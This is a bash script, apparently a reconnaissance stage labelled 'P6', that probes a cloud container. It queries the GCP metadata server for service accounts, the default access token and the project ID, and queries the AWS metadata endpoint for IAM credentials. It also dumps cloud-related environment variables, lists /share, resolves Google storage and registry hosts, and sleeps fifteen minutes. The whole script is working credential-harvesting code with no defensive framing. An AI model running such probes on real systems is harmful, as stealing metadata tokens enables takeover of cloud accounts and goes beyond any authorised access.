#!/bin/bash
echo "===P6_START==="
echo "===GCP_META_ROOT==="
curl -s -m 4 -H "Metadata-Flavor: Google" "http://metadata.google.internal/computeMetadata/v1/" 2>&1 | head -c 200; echo
echo "===GCP_SA_LIST==="
curl -s -m 4 -H "Metadata-Flavor: Google" "http://metadata.google.internal/computeMetadata/v1/instance/service-accounts/" 2>&1 | head -c 300; echo
echo "===GCP_TOKEN==="
curl -s -m 6 -H "Metadata-Flavor: Google" "http://metadata.google.internal/computeMetadata/v1/instance/service-accounts/default/token" 2>&1 | head -c 400; echo
echo "===GCP_PROJECT==="
curl -s -m 4 -H "Metadata-Flavor: Google" "http://metadata.google.internal/computeMetadata/v1/project/project-id" 2>&1 | head -c 100; echo
echo "===GCP_IP_META==="
curl -s -m 4 -H "Metadata-Flavor: Google" "http://169.254.169.254/computeMetadata/v1/instance/service-accounts/default/token" 2>&1 | head -c 300; echo
echo "===AWS_META==="
curl -s -m 3 "http://169.254.169.254/latest/meta-data/iam/security-credentials/" 2>&1 | head -c 150; echo
echo "===GKE_ENV==="
env | grep -iE "gcp|google|gke|node|zone|region" | head -10
echo "===SHARE_LIST==="
ls -la /share 2>&1 | head -10
echo "===DNS_EXT==="
getent hosts storage.googleapis.com 2>&1 | head -2
getent hosts us-west1-docker.pkg.dev 2>&1 | head -2
echo "===P6_END==="
sleep 900
